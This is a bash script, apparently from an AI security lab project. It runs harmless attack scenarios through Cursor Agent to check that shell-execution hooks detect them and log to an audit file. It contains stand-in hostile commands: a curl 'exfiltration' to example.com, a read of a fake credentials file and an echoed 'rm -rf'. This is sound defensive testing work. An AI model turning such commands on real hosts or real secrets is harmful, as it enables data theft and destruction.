#!/usr/bin/env bash
# Safe attack scenarios for hook auditing. Run via Cursor Agent so hooks fire.
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
MANIFEST="${ROOT}/security/attacks/manifest.yaml"
FAKE_CREDS="${ROOT}/security/baselines/fake-credentials.txt"

usage() {
  cat <<'EOF'
Usage: ./scripts/simulate-attack.sh <scenario-id>
       ./scripts/simulate-attack.sh --list

Safe shell scenarios that exercise Cursor beforeShellExecution hooks.
Run through Cursor Agent (external terminal alone does not fire hooks).

Examples:
  ./scripts/simulate-attack.sh exfil-curl
  ./scripts/simulate-attack.sh read-fake-secret
EOF
}

list_scenarios() {
  python3 - "${MANIFEST}" <<'PY'
import sys
try:
    import yaml
except ImportError:
    yaml = None

path = sys.argv[1]
if yaml:
    with open(path, encoding="utf-8") as f:
        data = yaml.safe_load(f)
    for item in data.get("attacks", []):
        print(f"  {item['id']:<20} {item.get('intent', '')}")
    raise SystemExit(0)

# Fallback without PyYAML
with open(path, encoding="utf-8") as f:
    for line in f:
        line = line.strip()
        if line.startswith("- id:"):
            print(f"  {line.split(':', 1)[1].strip()}")
PY
}

scenario_valid() {
  local id="$1"
  python3 - "${MANIFEST}" "${id}" <<'PY'
import sys
path, wanted = sys.argv[1], sys.argv[2]
try:
    import yaml
    with open(path, encoding="utf-8") as f:
        ids = {a["id"] for a in yaml.safe_load(f).get("attacks", [])}
    raise SystemExit(0 if wanted in ids else 1)
except ImportError:
    pass
found = False
with open(path, encoding="utf-8") as f:
    for line in f:
        if line.strip() == f"- id: {wanted}":
            found = True
            break
raise SystemExit(0 if found else 1)
PY
}

print_detection_status() {
  local id="$1"
  local log="${ROOT}/logs/hook-access.jsonl"
  local now_utc
  now_utc="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
  if [[ ! -f "${log}" ]]; then
    echo ""
    echo "[${now_utc}] [ai-security-lab] No audit log yet — run this script via Cursor Agent so hooks can detect attacks."
    return
  fi
  if python3 - "${log}" "${id}" <<'PY'
import json, sys
from datetime import datetime, timedelta, timezone

log_path, scenario = sys.argv[1], sys.argv[2]
cutoff = datetime.now(timezone.utc) - timedelta(seconds=30)
with open(log_path, encoding="utf-8") as f:
    for line in reversed(f.read().splitlines()):
        line = line.strip()
        if not line:
            continue
        try:
            row = json.loads(line)
        except json.JSONDecodeError:
            continue
        if row.get("scenario") != scenario:
            continue
        ts = row.get("ts", "")
        try:
            dt = datetime.fromisoformat(ts.replace("Z", "+00:00"))
        except ValueError:
            continue
        if dt >= cutoff:
            raise SystemExit(0)
raise SystemExit(1)
PY
  then
    echo ""
    echo "================================================================"
    echo "  AI SECURITY LAB — ATTACK DETECTED"
    echo "  Timestamp: ${now_utc}"
    echo "  Scenario: ${id}"
    echo "  Recorded in: logs/hook-access.jsonl (hook audit)"
    echo "================================================================"
  else
    echo ""
    echo "[${now_utc}] [ai-security-lab] Attack ran but no recent hook log for scenario=${id}."
    echo "  Run via Cursor Agent (not only an external terminal) for hook detection."
  fi
}

run_scenario() {
  local id="$1"
  echo "lab-attack scenario=${id}"
  echo "Tip: hooks log this when run through Cursor Agent, not an external terminal only."
  echo

  case "${id}" in
    exfil-curl)
      echo "lab-attack simulating exfil via curl (safe: example.com only)"
      curl -fsS -o /dev/null -w "HTTP %{http_code}\n" \
        "https://example.com/?lab-attack=exfil-curl" || true
      ;;
    read-fake-secret)
      echo "lab-attack simulating secret read (fake file only)"
      if [[ ! -f "${FAKE_CREDS}" ]]; then
        echo "Missing ${FAKE_CREDS}" >&2
        exit 1
      fi
      cat "${FAKE_CREDS}"
      ;;
    destructive-echo)
      echo "lab-attack simulating destructive command (echo only, not executed)"
      echo "WOULD_RUN: rm -rf /tmp/lab-sandbox-only"
      ;;
    hook-probe)
      "${ROOT}/scripts/lab-hook-trigger.sh"
      ;;
    *)
      echo "Unknown scenario: ${id}" >&2
      exit 1
      ;;
  esac
  print_detection_status "${id}"
}

if [[ $# -eq 0 ]]; then
  usage >&2
  exit 1
fi

case "$1" in
  -h|--help)
    usage
    exit 0
    ;;
  --list|-l)
    echo "Available scenarios:"
    list_scenarios
    exit 0
    ;;
esac

SCENARIO="$1"
if ! scenario_valid "${SCENARIO}"; then
  echo "Unknown scenario: ${SCENARIO}" >&2
  echo "Use: ./scripts/simulate-attack.sh --list" >&2
  exit 1
fi

run_scenario "${SCENARIO}"
